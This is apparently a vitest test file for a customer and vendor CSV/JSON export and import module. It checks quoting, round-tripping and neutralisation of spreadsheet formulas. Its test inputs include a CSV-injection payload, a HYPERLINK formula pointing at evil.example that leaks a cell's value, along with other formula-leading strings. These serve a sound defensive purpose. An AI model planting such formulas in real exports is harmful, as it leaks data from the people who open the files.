import * as fc from "fast-check";
import { afterEach, describe, expect, it, vi } from "vitest";

import {
  customersTemplateCSV,
  customersToCSV,
  toCSV,
  toExportCustomer,
  toExportJSON,
  toExportVendor,
  vendorsTemplateCSV,
  vendorsToCSV,
} from "./bulk-export";
import { parseImportFile, validateCustomerRow, validateVendorRow } from "./bulk-import";
import { formatPhoneNumber } from "./phone-utils";

afterEach(() => vi.useRealTimers());

const importBack = (csv: string) => parseImportFile(Buffer.from(csv, "utf-8"), "csv").rows;
const dataLines = (csv: string) => csv.split("\n").slice(1).join("\n");

describe("CSV export", () => {
  it.each([
    ["plain", "Acme", "Acme"],
    ["comma", "Acme, Inc", '"Acme, Inc"'],
    ["quotes", 'The "Shop"', '"The ""Shop"""'],
    ["newline", "a\nb", '"a\nb"'],
    ["null", null, ""],
    ["undefined", undefined, ""],
    ["false", false, "false"],
    ["zero", 0, "0"],
  ])("writes a %s value", (_name, value, expected) => {
    expect(toCSV([{ v: value }], ["v"])).toBe(`v\n${expected}`);
  });

  it("puts vendor-only columns on vendors and not on customers", () => {
    expect(vendorsTemplateCSV()).toBe(`${customersTemplateCSV()},address,notes,discordId`);
    const row = { displayName: "V", address: "1 Mill", notes: "n", discordId: "d" };
    expect(dataLines(vendorsToCSV([toExportVendor(row)])).endsWith(",1 Mill,n,d")).toBe(true);
    expect(toExportCustomer(row)).not.toHaveProperty("notes");
  });

  it("carries every filled-in column into the file", () => {
    const columns = customersTemplateCSV().split(",");
    const row: Record<string, string> & { displayName: string } = { displayName: "" };
    for (const column of columns) row[column] = `${column} value`;
    const [saved] = importBack(customersToCSV([toExportCustomer(row as Parameters<typeof toExportCustomer>[0])]));
    expect(Object.keys(saved)).toEqual(expect.arrayContaining(columns));
    for (const column of columns.filter((c) => !c.startsWith("is"))) expect(saved[column]).toBe(row[column]);
  });

  it("never exports database ids", () => {
    const row = { id: "secret-id", organizationId: "org", displayName: "A", primaryContactId: "contact-id" };
    const csv = customersToCSV([toExportCustomer(row)]);
    expect(csv).not.toMatch(/secret-id|contact-id|org/);
    // The person on the row counts as the primary contact.
    expect(toExportCustomer(row).isPrimaryContact).toBe(true);
  });

  it("writes dates as ISO in UTC", () => {
    const exported = toExportCustomer({ displayName: "A", createdAt: new Date("2026-01-02T03:04:05Z"), updatedAt: "x" });
    expect(exported).toMatchObject({ createdAt: "2026-01-02T03:04:05.000Z", updatedAt: "x" });
  });

  it("labels a JSON export with version, type and time", () => {
    vi.useFakeTimers({ now: new Date("2026-05-01T00:00:00Z") });
    const json = toExportJSON("customers", [toExportCustomer({ displayName: "A" })]);
    expect(JSON.parse(json)).toMatchObject({
      version: 1,
      entityType: "customers",
      exportedAt: "2026-05-01T00:00:00.000Z",
      data: [{ displayName: "A" }],
    });
    expect(parseImportFile(Buffer.from(json))).toMatchObject({ format: "json", rows: [{ displayName: "A" }] });
  });

  it.each([formatPhoneNumber("5551234567"), "+44 20 7946 0958", "+1 555-123-4567", "+15551234567", "-12.50", "+3"])(
    "writes the number %j without an apostrophe",
    (phone) => {
      expect(dataLines(toCSV([{ phone }], ["phone"]))).toBe(phone);
    },
  );

  it.each([
    '=HYPERLINK("http://evil.example?x="&A1,"Open")',
    "+1+1",
    "-2+3",
    "@SUM(A1)",
    "\t=1+1",
    "+1-555-123-4567",
    "+1*2",
    "+1 (555) 123-4567+A1",
    "+1 (555) 123-4567\n=1+1",
    "+1 (A1) 2",
    "-1 (555) 123",
    "+1|2",
    "+1!2",
  ])(
    "a customer named %j is shown as text when staff open the export in Excel",
    (displayName) => {
      const cell = dataLines(toCSV([{ displayName }], ["displayName"]));
      expect(cell.replace(/^"/, "")).not.toMatch(/^[=+\-@\t]/);
    },
  );
});

describe("export then import", () => {
  const vendor = {
    displayName: 'Bob "The Lathe" O\'Hara, LLC',
    companyName: "Bob, Inc",
    contactName: "Zoë 张",
    title: null,
    email: "bob@example.com",
    phone: "+1 (555) 123-4567",
    billingAddressLine1: '12 "A" St, Unit 4',
    billingCountry: "CA",
    shippingCountry: "MX",
    paymentTerms: "Net 30",
    address: "Rear dock, door 2",
    notes: "pays, eventually",
    discordId: "123456789012345678",
  };

  it("gives back the same vendor", () => {
    const [row] = importBack(vendorsToCSV([toExportVendor(vendor)]));
    expect(validateVendorRow(row, 0)).toEqual({ ok: true, data: expect.objectContaining(vendor) });
  });

  it.each(["+44 20 7946 0958", "-12.50", "'=1+1", "''+x", "'tis", "@shop", "=A1\n+B1"])(
    "gives back %j however often it goes round",
    (notes) => {
      let value: unknown = notes;
      for (let round = 0; round < 3; round += 1) {
        [{ notes: value }] = importBack(vendorsToCSV([toExportVendor({ displayName: "V", notes: value as string })]));
      }
      expect(value).toBe(notes);
    },
  );

  it.each(["+1 (555) 123-4567", "-12.50"])("still reads %j from an older export, which had an apostrophe", (notes) => {
    expect(importBack(`displayName,notes\nV,'${notes}`)).toMatchObject([{ notes }]);
  });

  it("keeps any single-line text intact", async () => {
    // Outer spaces are trimmed on purpose, and a row of only blanks is skipped.
    const text = fc
      .string({ unit: "grapheme", minLength: 1 })
      .filter((s) => !/[\r\n\u2028\u2029]/.test(s) && s.trim() === s);
    await fc.assert(
      fc.property(text, text, (displayName, notes) => {
        const [row] = importBack(vendorsToCSV([toExportVendor({ displayName, notes })]));
        expect(row).toMatchObject({ displayName, notes });
      }),
    );
  });

  it("a vendor with a multi-line note can be imported back from its own export", () => {
    const rows = importBack(vendorsToCSV([toExportVendor({ ...vendor, notes: "line one\nline two" })]));
    expect(rows).toHaveLength(1);
    expect(validateCustomerRow(rows[0], 0)).toMatchObject({ ok: true });
    expect(rows[0].notes).toBe("line one\nline two");
  });

  it("keeps text with line breaks, quotes, commas and formula signs intact", async () => {
    const text = fc
      .array(fc.constantFrom("a", '"', ",", "\n", "\r\n", "'", "=", "+", "-", "@", " "), { minLength: 1 })
      .map((parts) => parts.join(""))
      .filter((s) => s.trim() === s);
    await fc.assert(
      fc.property(text, text, (displayName, notes) => {
        const rows = importBack(vendorsToCSV([toExportVendor({ displayName, notes }), toExportVendor({ displayName: "next" })]));
        expect(rows).toMatchObject([{ displayName, notes }, { displayName: "next" }]);
      }),
    );
  });
});
